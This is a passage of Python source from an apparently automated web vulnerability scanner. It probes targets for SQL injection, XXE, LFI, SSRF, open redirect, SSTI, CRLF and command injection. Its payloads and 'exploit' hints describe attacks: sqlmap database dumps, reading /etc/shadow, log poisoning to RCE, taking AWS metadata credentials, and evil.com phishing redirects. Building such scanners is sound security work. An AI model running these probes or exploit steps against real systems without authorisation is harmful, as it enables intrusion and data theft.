            # 500s on any quote (input validator) trips the escaped
            # control and is suppressed; a parameterized app never
            # 5xxs on the breaker. Candidate only (LIKELY): the
            # validator's LIKE boolean differential proves it.
            if status_oracle is not None and not re.fullmatch(
                    r"[+-]?\d+(?:\.\d+)?", orig_val):
                controls_clean = True
                control_statuses: Dict[str, int] = {}
                for control_val in ("wrcontrol123", f"{orig_val}''",
                                    f'{orig_val}"'):
                    try:
                        c_status, _, c_body, _ = \
                            await self._dispatch_target_probe(
                                session, target, control_val, proxy,
                                allow_redirects=True)
                    except (aiohttp.ClientError, asyncio.TimeoutError):
                        controls_clean = False
                        break
                    control_statuses[control_val] = c_status
                    if c_status >= 500 or _SQLI_ERROR_PATTERNS.search(c_body):
                        controls_clean = False
                        break
                if controls_clean:
                    payload, p_status, url = status_oracle
                    self._add_finding(_sqli_finding(
                        payload,
                        "error-status differential",
                        f"Baseline: HTTP {baseline_status}\n"
                        f"Payload: {payload} -> HTTP {p_status} "
                        f"(masked error, no SQL text leaked)\n"
                        f"Controls clean: {control_statuses}\n"
                        f"URL: {url[:200]}",
                        url,
                        {"payload_true": f"{orig_val}%' AND '%'='",
                         "payload_false": f"{orig_val}%' AND '%'='x",
                         "control_statuses": control_statuses},
                    ))
                    return

            # Assignment-inert catalog target: benign and
            # true-condition assignment probes were byte-identical,
            # so boolean-blind pairs cannot diverge. Error-based
            # probes above already ran.
            _bh = target.get("_assign_benign_hash")
            if _bh and _bh == target.get("_assign_true_hash"):
                return
            # Catalog targets already received the assignment
            # true/false differential (structured success oracle);
            # generic boolean-blind pairs re-ask the same question
            # with a weaker length/similarity oracle at 10 req per
            # target. Error-based probes above still ran.
            if target.get("catalog") and \
                    target.get("_assign_statuses"):
                return

            # Test boolean-blind & numeric-context SQLi: compare true vs false conditions
            bool_pairs = [
                # LIKE-pattern context (name LIKE '%q%'): close the
                # pattern, then compare '%'='%' (true) vs '%'='x%'
                # (false). Plain ' AND '1'='1 leaves the trailing %'
                # inside the compared literal and never diverges.
                (f"{orig_val}%' AND '%'='", f"{orig_val}%' AND '%'='x"),
                (f"{orig_val}' OR '1'='1", f"{orig_val}' AND '1'='2"),
                (f'{orig_val}" OR "1"="1', f'{orig_val}" AND "1"="2'),
                (f"{orig_val} AND 1=1", f"{orig_val} AND 1=2"),
                (f"{orig_val} OR 1=1", f"{orig_val} AND 1=2"),
            ]
            if re.fullmatch(r"\d+", orig_val):
                num_val = int(orig_val)
                bool_pairs.append((f"{num_val + 1}-1", f"{num_val + 1}-2"))
            for true_payload, false_payload in bool_pairs:
                try:
                    true_status, _, true_body, true_url = await self._dispatch_target_probe(
                        session, target, true_payload, proxy, allow_redirects=True,
                    )
                    true_len = len(true_body)

                    false_status, _, false_body, _ = await self._dispatch_target_probe(
                        session, target, false_payload, proxy, allow_redirects=True,
                    )
                    false_len = len(false_body)

                    true_matches = (
                        true_status == baseline_status
                        and abs(true_len - baseline_len) <= max(20, int(baseline_len * 0.1))
                        and difflib.SequenceMatcher(None, baseline_body[:2000], true_body[:2000]).ratio() >= 0.80
                    )
                    if not true_matches:
                        continue
                    false_sim = difflib.SequenceMatcher(
                        None, baseline_body[:2000], false_body[:2000]).ratio()
                    # WAF blocks, rate limits, and gateway errors are not SQL boolean divergence
                    non_sqli_false_statuses = (0, 403, 429, 502, 503, 504)
                    false_diverges = (
                        false_status not in non_sqli_false_statuses
                        and (
                            false_status != baseline_status
                            or abs(false_len - baseline_len) > max(20, int(baseline_len * 0.2))
                            or false_sim < 0.75
                            # Short structured bodies ({"present":true}
                            # vs {"present":false}) diverge by one
                            # token: similarity/length gates miss it,
                            # but TRUE matching baseline while FALSE
                            # differs from both is the same oracle. A
                            # parameterized endpoint returns the
                            # not-found body for TRUE too, so
                            # true_matches already excludes it.
                            or (false_body != true_body
                                and false_body != baseline_body
                                and true_body == baseline_body)
                        )
                    )

                    if false_diverges:
                        self._add_finding(Finding(
                            severity=Severity.HIGH,
                            category="vulns",
                            title=f"SQLi (blind): {target['param']} @ {urlparse(target['base_url']).path}",
                            description=f"Possible boolean-blind SQL injection. "
                                        f"TRUE condition returns {true_len} bytes (HTTP {true_status}, similar to baseline {baseline_len}), "
                                        f"FALSE condition returns {false_len} bytes (HTTP {false_status}). "
                                        f"This suggests the parameter is used in a SQL WHERE clause.",
                            evidence=f"Baseline: {baseline_len}b ({baseline_status}), TRUE ({true_payload}): {true_len}b ({true_status}), FALSE ({false_payload}): {false_len}b ({false_status})",
                            url=true_url[:2000],
                            confidence="LIKELY",
                            remediation="Use parameterized queries. Verify manually with sqlmap.",
                            metadata={
                                "vuln_type": "SQL Injection (boolean-blind)",
                                "parameter": target["param"],
                                "payload": true_payload,
                                "payload_true": true_payload,
                                "payload_false": false_payload,
                                "original": target.get("original", ""),
                                "method": target.get("method", "GET"),
                                "content_type": target.get("content_type", "query"),
                                "all_params": dict(target.get("all_params") or {}),
                                "baseline_size": baseline_len,
                                "true_size": true_len,
                                "false_size": false_len,
                                "exploit": f"Boolean-blind SQLi in '{target['param']}'. "
                                           f"Use sqlmap: sqlmap -u '{target['base_url']}?{target['param']}=test' --dbs",
                                "impact": "Full database extraction via boolean inference",
                                "cwe": "CWE-89",
                                "owasp": "A03:2021 Injection",
                                "time_to_exploit": "~10 minutes with sqlmap",
                            },
                        ))
                        return
                except (aiohttp.ClientError, asyncio.TimeoutError):
                    continue

        if sem is not None:
            async with sem:
                await _body()
        else:
            await _body()

    # ------------------------------------------------------------------
    # XXE Testing (XML body targets mined from JS DOM builders)
    # ------------------------------------------------------------------

    async def _test_xxe(self, session, sem, target, proxy) -> None:
        """Candidate XXE via internal-entity expansion differential.

        Internal expansion alone is not proof (hardened parsers may
        expand internal entities while blocking external ones); the
        XXE validator decides on a local differential (expansion
        limit / parameter-entity canary), never file exfiltration.
        """
        from ..validation.file_ssrf import build_xml_body

        elements = list(target.get("xml_elements") or [])
        root = (elements or ["root"])[0]
        canary = f"wrxxe{secrets.token_hex(5)}"

        async def _post(body: str):
            self._requests_sent = getattr(self, "_requests_sent", 0) + 1
            async with session.post(
                    target["base_url"], data=body.encode(),
                    headers={"Content-Type": "application/xml"},
                    proxy=proxy, allow_redirects=True) as resp:
                return resp.status, await resp.text(errors="ignore")

        try:
            _bs, benign_body = await _post(
                build_xml_body(elements, "wrbenign123"))
            if canary in benign_body:
                return
            status, body = await _post(build_xml_body(
                elements, "&wrxxe;",
                doctype=f'<!DOCTYPE {root} '
                        f'[<!ENTITY wrxxe "{canary}">]>'))
        except (aiohttp.ClientError, asyncio.TimeoutError):
            return
        if canary in body:
            self._add_finding(Finding(
                severity=Severity.HIGH,
                category="vulns",
                title=f"XXE: xml @ {urlparse(target['base_url']).path}",
                description=(
                    "XML parser expands internal DTD entities "
                    f"(canary {canary} reflected); proof is "
                    "decided by the XXE validator's local "
                    "differential."),
                evidence=f"Internal entity canary reflected: {canary}",
                url=target["base_url"][:2000],
                confidence="LIKELY",
                remediation=(
                    "Disable DTD processing / external entities in "
                    "the XML parser (disallow DOCTYPE or set "
                    "XMLConstants.ACCESS_EXTERNAL_DTD to empty)."),
                metadata={
                    "vuln_type": "XXE (XML External Entity)",
                    "parameter": "__xml__",
                    "payload": f'<!ENTITY wrxxe "{canary}">',
                    "method": "POST",
                    "content_type": "xml",
                    "xml_elements": elements,
                    "cwe": "CWE-611",
                    "owasp": "A05:2021 Security Misconfiguration",
                },
            ))

    # ------------------------------------------------------------------
    # LFI Testing
    # ------------------------------------------------------------------

    async def _test_lfi(self, session, sem, target, proxy, baseline_cache=None) -> None:
        """Test for Local File Inclusion via path traversal."""
        param_lower = target["param"].lower()
        file_params = ("file", "path", "page", "include", "template", "doc",
                       "folder", "dir", "load", "read", "download", "view",
                       "content", "module", "name", "url", "src", "img")
        if not any(fp in param_lower for fp in file_params):
            return
        # Weak hint only ("name" substring: username, name, ...):
        # traversal-to-passwd/win.ini payloads are the proof class;
        # the config-file tail (properties/web.xml/.env) is reserved
        # for strong file-shaped parameters. This was the second
        # largest catalog-generic cost (15 req x every name param).
        strong = any(fp in param_lower for fp in file_params
                     if fp != "name")
        payloads = _LFI_PAYLOADS if strong else _LFI_PAYLOADS[:7]

        async def _body() -> None:
            baseline_body = ""
            try:
                _, _, baseline_body, _ = await self._get_baseline(
                    session, target, proxy, baseline_cache=baseline_cache,
                )
            except Exception:
                baseline_body = ""

            for payload, signature in payloads:
                if signature in baseline_body:
                    continue
                try:
                    status, _, body, url = await self._dispatch_target_probe(
                        session, target, payload, proxy, allow_redirects=True,
                    )
                    if status != 200:
                        continue
                    if signature in body:
                        self._add_finding(Finding(
                            severity=Severity.CRITICAL,
                            category="vulns",
                            title=f"LFI: {target['param']} @ {urlparse(target['base_url']).path}",
                            description=f"Local File Inclusion candidate. "
                                        f"Parameter '{target['param']}' reads arbitrary files from the server. "
                                        f"Successfully read system file via path traversal.",
                            evidence=f"Payload: {payload}\nSignature found: {signature}\nURL: {url[:200]}",
                            url=url[:2000],
                            confidence="LIKELY",
                            remediation="Never use user input in file paths. Use a whitelist of allowed files. "
                                        "If dynamic file loading is needed, use an ID->filename mapping, not raw paths.",
                            metadata={
                                "vuln_type": "Local File Inclusion",
                                "parameter": target["param"],
                                "payload": payload,
                                "method": target.get("method", "GET"),
                                "content_type": target.get(
                                    "content_type", "query"),
                                "original": target.get("original", ""),
                                "all_params": dict(
                                    target.get("all_params") or {}),
                                "file_read": signature,
                                "exploit": f"Read any file: ?{target['param']}=../../etc/shadow for password hashes. "
                                           f"Log poisoning -> RCE: inject PHP into access.log then include it. "
                                           f"PHP filter chain for source code: php://filter/convert.base64-encode/resource=config.php",
                                "impact": "Arbitrary file read, potential RCE via log poisoning or PHP wrappers",
                                "cwe": "CWE-98",
                                "owasp": "A03:2021 Injection",
                                "time_to_exploit": "~3 minutes",
                            },
                        ))
                        return
                except (aiohttp.ClientError, asyncio.TimeoutError):
                    continue

        if sem is not None:
            async with sem:
                await _body()
        else:
            await _body()

    # ------------------------------------------------------------------
    # SSRF Testing
    # ------------------------------------------------------------------

    async def _test_ssrf(self, session, sem, target, proxy, baseline_cache=None) -> None:
        """Test for Server-Side Request Forgery."""
        param_lower = target["param"].lower()
        url_params = ("url", "uri", "link", "href", "src", "redirect", "next",
                      "target", "dest", "callback", "return", "fetch", "proxy",
                      "webhook", "endpoint", "host", "site", "feed", "api")
        if not any(up in param_lower for up in url_params):
            return

        async def _body() -> None:
            orig_body_lower = ""
            try:
                _, _, orig_body, _ = await self._get_baseline(
                    session, target, proxy, baseline_cache=baseline_cache,
                )
                orig_body_lower = orig_body.lower()
            except Exception:
                orig_body_lower = ""

            for ssrf_url in _SSRF_PAYLOADS:
                try:
                    status, _, body, url = await self._dispatch_target_probe(
                        session, target, ssrf_url, proxy, allow_redirects=True,
                    )
                    body_lower = body.lower()

                    if ssrf_url.startswith("file://"):
                        if "root:x:0:0:" in body and \
                                "root:x:0:0:" not in orig_body_lower:
                            confidence = "LIKELY"
                            desc = ("Server fetched local file via "
                                    f"{ssrf_url} (passwd signature)")
                        else:
                            continue
                    elif "169.254.169.254" in ssrf_url or "metadata.google.internal" in ssrf_url:
                        ssrf_l = ssrf_url.lower()
                        imds_body = body_lower.replace(ssrf_l, "").replace(
                            urllib.parse.quote(ssrf_l, safe=""), ""
                        )
                        emerged_imds = [
                            sig for sig in _IMDS_SIGNATURES
                            if sig in imds_body and sig not in orig_body_lower
                        ]
                        if emerged_imds:
                            confidence = "LIKELY"
                            provider = (
                                "GCP" if "metadata.google.internal" in ssrf_url
                                else "Azure" if "/metadata/instance" in ssrf_url
                                else "AWS"
                            )
                            desc = f"{provider} metadata endpoint accessible via SSRF (signatures: {', '.join(emerged_imds)})"
                        else:
                            continue
                    elif status == 200 and len(body) > 100 and any(h in ssrf_url for h in ("localhost", "127.0.0.1", "[::1]")):
                        orig_has_sig = ("127.0.0.1" in orig_body_lower or "root:" in orig_body_lower)
                        # Strip echoed SSRF payload (raw, URL-encoded, and host-only forms) so reflection isn't mistaken for fetch
                        ssrf_l = ssrf_url.lower()
                        stripped_body = body_lower.replace(ssrf_l, "").replace(urllib.parse.quote(ssrf_l, safe=""), "")
                        ssrf_host = (urlparse(ssrf_url).hostname or "").lower()
                        if ssrf_host == "127.0.0.1":
                            stripped_body = re.sub(r"https?://127\.0\.0\.1(?::\d+)?/?", "", stripped_body)
                        if not orig_has_sig and ("127.0.0.1" in stripped_body or "root:" in stripped_body):
                            confidence = "LIKELY"
                            desc = f"SSRF likely — server fetched internal content from {ssrf_url}"
                        else:
                            continue
                    else:
                        continue

                    self._add_finding(Finding(
                        severity=Severity.HIGH,
                        category="vulns",
                        title=f"SSRF: {target['param']} @ {urlparse(target['base_url']).path}",
                        description=f"Server-Side Request Forgery detected. {desc}",
                        evidence=f"Payload: {ssrf_url}\nResponse: {len(body)} bytes\nURL: {url[:200]}",
                        url=url[:2000],
                        confidence=confidence,
                        remediation="Validate and whitelist allowed URLs/domains. Block internal IP ranges. "
                                    "Use a URL parser to reject private/loopback addresses.",
                        metadata={
                            "vuln_type": "Server-Side Request Forgery",
                            "parameter": target["param"],
                            "payload": ssrf_url,
                            "method": target.get("method", "GET"),
                            "content_type": target.get(
                                "content_type", "query"),
                            "original": target.get("original", ""),
                            "all_params": dict(
                                target.get("all_params") or {}),
                            "exploit": f"Access internal services: ?{target['param']}=http://169.254.169.254/latest/meta-data/iam/security-credentials/ "
                                       f"for AWS keys. Scan internal network: ?{target['param']}=http://192.168.1.X:PORT/",
                            "impact": "Internal network access, cloud credential theft, port scanning",
                            "cwe": "CWE-918",
                            "owasp": "A10:2021 SSRF",
                            "time_to_exploit": "~5 minutes",
                        },
                    ))
                    return
                except (aiohttp.ClientError, asyncio.TimeoutError):
                    continue

        if sem is not None:
            async with sem:
                await _body()
        else:
            await _body()

    # ------------------------------------------------------------------
    # Open Redirect Testing
    # ------------------------------------------------------------------

    @staticmethod
    def _dom_redirect_evidence(body: str, param: str) -> str:
        """DOM open-redirect taint evidence in a page body, or ''.

        Client-side redirectors (disclaimer/interstitial pages) never
        emit a Location header: script reads the destination from
        the URL and assigns it to location.  Require all three legs
        in the same body -- a navigation sink, a URL source, and a
        tie to *this* parameter name (indexOf("url="),
        URLSearchParams.get('url'), params["url"]) -- so generic
        location assignments and unrelated params stay silent.
        """
        if not body or not param:
            return ""
        sink = re.search(
            r"(?:window\s*\.\s*)?(?:opener\s*\.\s*)?location"
            r"(?:\s*\.\s*href)?\s*=(?!=)"
            r"|location\s*\.\s*(?:replace|assign)\s*\("
            r"|window\s*\.\s*open\s*\(",
            body)
        if not sink:
            return ""
        source = re.search(
            r"document\s*\.\s*(?:URL|location|referrer)"
            r"|location\s*\.\s*(?:search|hash|href)"
            r"|URLSearchParams",
            body)
        if not source:
            return ""
        p = re.escape(param)
        tie = re.search(
            r"""indexOf\s*\(\s*['"]""" + p + r"""=['"]"""
            r"""|\.get\s*\(\s*['"]""" + p + r"""['"]"""
            r"""|\[\s*['"]""" + p + r"""['"]\s*\]""",
            body)
        if not tie:
            return ""
        snippet = body[max(0, sink.start() - 80):sink.end() + 80]
        return " ".join(snippet.split())[:240]

    async def _test_redirect(self, session, sem, target, proxy) -> None:
        """Test for open redirect vulnerabilities."""
        param_lower = target["param"].lower()
        redirect_params = ("redirect", "url", "next", "return", "returnto", "goto",
                           "continue", "dest", "destination", "redir", "return_url",
                           "callback", "forward", "out", "view", "target", "rurl")
        if not any(rp in param_lower for rp in redirect_params):
            return

        async def _body() -> None:
            dom_checked = False
            for payload in _REDIRECT_PAYLOADS:
                try:
                    status, resp_headers, resp_body, url = await self._dispatch_target_probe(
                        session, target, payload, proxy, allow_redirects=False,
                    )
                    # DOM redirector: 200 page whose script navigates
                    # to the URL-supplied destination.  Check once --
                    # the taint pattern is in the static body.
                    if status == 200 and not dom_checked:
                        dom_checked = True
                        evidence = self._dom_redirect_evidence(
                            resp_body or "", target["param"])
                        if evidence:
                            self._add_finding(Finding(
                                severity=Severity.MEDIUM,
                                category="vulns",
                                title=f"DOM Open Redirect: {target['param']} @ {urlparse(target['base_url']).path}",
                                description=(
                                    f"Client-side open redirect. Page script reads "
                                    f"parameter '{target['param']}' from the URL and "
                                    f"assigns it to a navigation sink without "
                                    f"validation, so a crafted link sends victims "
                                    f"to an attacker-chosen site (including "
                                    f"javascript: URIs in some browsers)."),
                                evidence=f"Sink/source pattern: {evidence}\nURL: {url[:200]}",
                                url=url[:2000],
                                confidence="LIKELY",
                                remediation="Validate the destination against an allowlist of relative paths/domains before navigating; never assign raw URL parameters to location.",
                                metadata={
                                    "vuln_type": "DOM Open Redirect",
                                    "parameter": target["param"],
                                    "method": target.get("method", "GET"),
                                    "content_type": target.get("content_type", "query"),
                                    "original": target.get("original", ""),
                                    "all_params": dict(target.get("all_params") or {}),
                                    "cwe": "CWE-601",
                                    "owasp": "A01:2021 Broken Access Control",
                                },
                            ))
                            return
                    if status in (301, 302, 303, 307, 308):
                        location = resp_headers.get("location", "")
                        from ..validation.redirect import (
                            browser_redirect_host)
                        loc_host = browser_redirect_host(
                            location,
                            base_scheme=urlparse(
                                target["base_url"]).scheme)
                        if loc_host and (loc_host == "evil.com" or loc_host.endswith(".evil.com")):
                            self._add_finding(Finding(
                                severity=Severity.MEDIUM,
                                category="vulns",
                                title=f"Open Redirect: {target['param']} @ {urlparse(target['base_url']).path}",
                                description=f"Open redirect candidate. "
                                            f"Parameter '{target['param']}' controls the redirect destination. "
                                            f"Server redirects to external URL.",
                                evidence=f"Payload: {payload}\nLocation: {location}\nURL: {url[:200]}",
                                url=url[:2000],
                                confidence="LIKELY",
                                remediation="Validate redirect URLs against a whitelist of allowed domains. "
                                            "Use relative paths for redirects. Never use raw user input in Location header.",
                                metadata={
                                    "vuln_type": "Open Redirect",
                                    "parameter": target["param"],
                                    "payload": payload,
                                    "redirect_to": location,
                                    "method": target.get("method", "GET"),
                                    "exploit": f"Craft phishing URL: {target['base_url']}?{target['param']}=https://evil.com/login "
                                               f"Victim sees legitimate domain in URL bar but is redirected to attacker's fake login page. "
                                               f"Also usable to bypass SSRF filters or chain with OAuth token theft.",
                                    "impact": "Phishing, OAuth token theft, SSRF filter bypass",
                                    "cwe": "CWE-601",
                                    "owasp": "A01:2021 Broken Access Control",
                                    "time_to_exploit": "~1 minute",
                                },
                            ))
                            return
                except (aiohttp.ClientError, asyncio.TimeoutError):
                    continue

        if sem is not None:
            async with sem:
                await _body()
        else:
            await _body()

    # ------------------------------------------------------------------
    # SSTI (Server-Side Template Injection) Testing
    # ------------------------------------------------------------------

    async def _test_ssti(self, session, sem, target, proxy, baseline_cache=None) -> None:
        """Test for SSTI via randomized arithmetic canaries (candidate only; validator proves VERIFIED)."""
        async def _body() -> None:
            try:
                _, _, baseline_body, _ = await self._get_baseline(
                    session, target, proxy, baseline_cache=baseline_cache,
                )
            except Exception:
                baseline_body = ""

            syntaxes = (
                ("{{", "}}", "Jinja2/Twig/Nunjucks"),
                ("${", "}", "Freemarker/EL/Mako"),
                ("#{", "}", "Ruby/Spring-EL"),
                ("<%=", "%>", "ERB/EJS"),
            )
            for pre, suf, engine_hint in syntaxes:
                a1 = secrets.randbelow(700) + 300
                b1 = secrets.randbelow(700) + 300
                tok1 = secrets.token_hex(3)
                payload1 = f"wrst{tok1}{pre}{a1}*{b1}{suf}end{tok1}"
                expected1 = f"wrst{tok1}{a1 * b1}end{tok1}"
                try:
                    status1, _, body1, url1 = await self._dispatch_target_probe(
                        session, target, payload1, proxy, allow_redirects=True,
                    )
                except (aiohttp.ClientError, asyncio.TimeoutError):
                    continue
                if status1 == 0 or expected1 in baseline_body:
                    continue
                if _norm_body(body1, payload1) == _norm_body(
                        baseline_body,
                        str(target.get("original", "") or "")) \
                        and payload1 not in body1:
                    return  # parameter ignored: no syntax will evaluate
                if expected1 not in body1.replace(payload1, ""):
                    continue

                self._add_finding(Finding(
                    severity=Severity.CRITICAL,
                    category="vulns",
                    title=f"SSTI ({engine_hint}): {target['param']} @ {urlparse(target['base_url']).path}",
                    description=(
                        f"Server-Side Template Injection candidate in parameter '{target['param']}'. "
                        f"A randomized {engine_hint} arithmetic expression evaluated server-side "
                        "to its wrapped product; proof-based validation confirms with a second round."
                    ),
                    evidence=f"Payload: {payload1} -> {expected1}",
                    url=url1[:2000],
                    confidence="LIKELY",
                    remediation=(
                        "Never concatenate untrusted input into template strings. Pass user input "
                        "strictly as template context variables and enable auto-escaping/sandboxing."
                    ),
                    metadata={
                        "vuln_type": f"Server-Side Template Injection ({engine_hint})",
                        "parameter": target["param"],
                        "payload": payload1,
                        "original": target.get("original", ""),
                        "all_params": dict(target.get("all_params") or {}),
                        "content_type": target.get("content_type", "query"),
                        "method": target.get("method", "GET"),
                        "ssti_prefix": pre,
                        "ssti_suffix": suf,
                        "engine_hint": engine_hint,
                        "cwe": "CWE-1336",
                        "owasp": "A03:2021 Injection",
                    },
                ))
                return

        if sem is not None:
            async with sem:
                await _body()
        else:
            await _body()

    # ------------------------------------------------------------------
    # CRLF / HTTP Response Splitting Testing
    # ------------------------------------------------------------------

    async def _test_crlf(self, session, sem, target, proxy, baseline_cache=None) -> None:
        """Test for CRLF header injection via a unique canary header (candidate only; validator proves VERIFIED)."""
        if target.get("content_type", "query") == "json":
            return

        async def _body() -> None:
            try:
                _, baseline_headers, _, _ = await self._get_baseline(
                    session, target, proxy, baseline_cache=baseline_cache,
                )
            except Exception:
                baseline_headers = {}

            if "x-wr-crlf" in baseline_headers:
                return

            tok = secrets.token_hex(6)
            payload = f"wr\r\nX-WR-CRLF: {tok}"
            try:
                status, resp_headers, _body_text, url = await self._dispatch_target_probe(
                    session, target, payload, proxy, allow_redirects=False,
                )
            except (aiohttp.ClientError, asyncio.TimeoutError):
                return

            injected = str(resp_headers.get("x-wr-crlf", "") or "").strip()
            if status != 0 and tok in injected:
                self._add_finding(Finding(
                    severity=Severity.HIGH,
                    category="vulns",
                    title=f"CRLF Header Injection: {target['param']} @ {urlparse(target['base_url']).path}",
                    description=(
                        f"CRLF injection candidate in parameter '{target['param']}'. "
                        "Supplying CR/LF sequences injected response header X-WR-CRLF "
                        "that was absent from the baseline response."
                    ),
                    evidence=f"X-WR-CRLF: {injected}",
                    url=url[:2000],
                    confidence="LIKELY",
                    remediation=(
                        "Strip or reject CR (\\r) and LF (\\n) characters in all values placed into "
                        "HTTP response headers, cookies, or redirect Location headers."
                    ),
                    metadata={
                        "vuln_type": "CRLF / HTTP Response Splitting",
                        "parameter": target["param"],
                        "payload": payload,
                        "original": target.get("original", ""),
                        "all_params": dict(target.get("all_params") or {}),
                        "method": target.get("method", "GET"),
                        "cwe": "CWE-93",
                        "owasp": "A03:2021 Injection",
                    },
                ))

        if sem is not None:
            async with sem:
                await _body()
        else:
            await _body()

    # ------------------------------------------------------------------
    # Command / Code Injection Testing
    # ------------------------------------------------------------------

    _CMDI_PARAM_HINTS = (
        "cmd", "command", "exec", "shell", "domain", "host", "hostname",
        "ip", "ping", "lookup", "nslookup", "dig", "val", "expression",
        "expr", "calc", "calculate", "input", "query", "search", "q",
        "name", "target", "address", "url", "file", "path",
        # Page/include selectors reach shell file-read contexts
        # (cat '<dir>/<content>') in classic form apps.
        "content", "page", "include", "template", "doc", "view",
    )
    # Strong hints also get the (slower) time differential when the
    # output canary cannot be seen (output-suppressed sinks).
    _CMDI_TIME_HINTS = (
        "cmd", "command", "exec", "shell", "domain", "host", "hostname",
        "ip", "ping", "lookup", "nslookup", "dig", "target", "address",
        "content", "page", "file", "path",
    )
    _CMDI_PATH_HINTS = (
        "cmd", "command", "exec", "shell", "ping", "lookup", "nslookup",
        "dig", "eval", "calc", "lab",
    )

    @staticmethod
    def _cmdi_payloads(original: str, tok: str, a: int, b: int):
        from ..injection_probes import cmdi_payloads
        return cmdi_payloads(original, tok, a, b)

    async def _test_command_injection(self, session, sem, target, proxy,
                                      baseline_cache=None) -> None:
        """Shell/eval injection via randomized arithmetic canaries.

        Utility lab inputs (domain lookup -> shell, expression ->
        eval) were never probed at all: no payload family existed.
        Candidate only; the validator replays a second canary.
        """
        param_lower = target["param"].lower()
        path_lower = urlparse(target["base_url"]).path.lower()
        if not (any(h == param_lower or h in param_lower
                    for h in self._CMDI_PARAM_HINTS)
                or any(h in path_lower for h in self._CMDI_PATH_HINTS)):
            return

        async def _body() -> None:
            from ..injection_probes import (
                cmdi_marker_present, cmdi_time_payloads)
            baseline_elapsed = None
            try:
                _t0 = time.monotonic()
                _, _, baseline_body, _ = await self._get_baseline(
                    session, target, proxy, baseline_cache=baseline_cache)
                baseline_elapsed = time.monotonic() - _t0
            except Exception:
                baseline_body = ""
            ignored_styles = set()
            tok = secrets.token_hex(3)
            a = secrets.randbelow(700) + 300
            b = secrets.randbelow(700) + 300
            for style, payload, expected in self._cmdi_payloads(
                    target.get("original", "") or "", tok, a, b):
                if expected in baseline_body:
                    return
                try:
                    status, _, body, url = \
                        await self._dispatch_target_probe(
                            session, target, payload, proxy,
                            allow_redirects=True)
                except (aiohttp.ClientError, asyncio.TimeoutError):
                    continue
                if status == 0:
                    continue
                if body == baseline_body and payload not in body:
                    # Ignored for this syntax class only: a quoted-context
                    # sink ignores unquoted styles yet evaluates later
                    # ones. Bail only once every class is ignored.
                    ignored_styles.add(style)
                    if {"shell", "quoted", "windows", "eval"} <= ignored_styles:
                        break  # output classes ignored; time may still fire
                    continue
                if cmdi_marker_present(body, payload, expected):
                    self._add_finding(Finding(
                        severity=Severity.CRITICAL,
                        category="vulns",
                        title=(f"Command Injection: {target['param']} @ "
                               f"{urlparse(target['base_url']).path}"),
                        description=(
                            f"Command/code injection candidate in "
                            f"parameter '{target['param']}'. A randomized "
                            f"{style} arithmetic canary evaluated "
                            f"server-side to its wrapped product; "
                            f"proof-based validation confirms with a "
                            f"second round."),
                        evidence=f"Payload: {payload} -> {expected}",
                        url=url[:2000],
                        confidence="LIKELY",
                        remediation=(
                            "Never pass user input to a shell or eval. "
                            "Use argument-array APIs with an allowlist "
                            "for utility inputs (host/domain/expression)."),
                        metadata={
                            "vuln_type": "Command Injection",
                            "parameter": target["param"],
                            "payload": payload,
                            "original": target.get("original", ""),
                            "all_params": dict(
                                target.get("all_params") or {}),
                            "content_type": target.get(
                                "content_type", "query"),
                            "method": target.get("method", "GET"),
                            "cmdi_style": style,
                            "csrf_header": target.get("csrf_header", ""),
                            "page_url": target.get("page_url", ""),
                            "cwe": "CWE-78",
                            "owasp": "A03:2021 Injection",
                        },
                    ))
                    return

            # Time differential for output-suppressed sinks (status
            # services that run a utility and discard its output).
            # Only strong hints, only on a fast baseline, and the
            # zero-delay control with the same separator shape must
            # stay fast -- a merely slow endpoint cannot pass.
            if not (any(h in param_lower for h in self._CMDI_TIME_HINTS)
                    or any(h in path_lower
                           for h in self._CMDI_PATH_HINTS)):
                return
            if baseline_elapsed is None or baseline_elapsed > 1.5:
                return
            delay = 3

            async def _timed(payload):
                t0 = time.monotonic()
                st, _h, _bd, u = await self._dispatch_target_probe(
                    session, target, payload, proxy,
                    allow_redirects=True)
                return st, time.monotonic() - t0, u

            for payload, control in cmdi_time_payloads(
                    target.get("original", "") or "", delay):
                try:
                    st, elapsed, url = await _timed(payload)
                    if st == 0 or elapsed < baseline_elapsed + delay - 0.7:
                        continue
                    _cst, c_elapsed, _cu = await _timed(control)
                    if c_elapsed > baseline_elapsed + 1.5:
                        continue
                    # Repeat once: a single slow response is not proof.
                    st2, elapsed2, url = await _timed(payload)
                    if st2 == 0 or elapsed2 < baseline_elapsed + delay - 0.7:
                        continue
                except (aiohttp.ClientError, asyncio.TimeoutError):
                    continue
                self._add_finding(Finding(
                    severity=Severity.CRITICAL,
                    category="vulns",
                    title=(f"Command Injection: {target['param']} @ "
                           f"{urlparse(target['base_url']).path}"),
                    description=(
                        f"Command injection candidate in parameter "
                        f"'{target['param']}' via time differential: a "
                        f"{delay}s sleep payload delayed the response "
                        f"twice while the zero-delay control stayed "
                        f"fast; output appears suppressed. "
                        f"Proof-based validation replays the "
                        f"differential."),
                    evidence=(
                        f"Baseline {baseline_elapsed:.2f}s, payload "
                        f"{payload!r} {elapsed:.2f}s / {elapsed2:.2f}s, "
                        f"control {control!r} {c_elapsed:.2f}s"),
                    url=url[:2000],
                    confidence="LIKELY",
                    remediation=(
                        "Never pass user input to a shell. Use "
                        "argument-array APIs with an allowlist for "
                        "utility inputs (host/domain/page)."),
                    metadata={
                        "vuln_type": "Command Injection",
                        "parameter": target["param"],
                        "payload": payload,
                        "original": target.get("original", ""),
                        "all_params": dict(target.get("all_params") or {}),
                        "content_type": target.get("content_type", "query"),
                        "method": target.get("method", "GET"),
                        "cmdi_style": "time",
                        "csrf_header": target.get("csrf_header", ""),
                        "page_url": target.get("page_url", ""),
                        "cwe": "CWE-78",
                        "owasp": "A03:2021 Injection",
                    },
                ))
                return

        if sem is not None:
            async with sem:
                await _body()
        else:
            await _body()
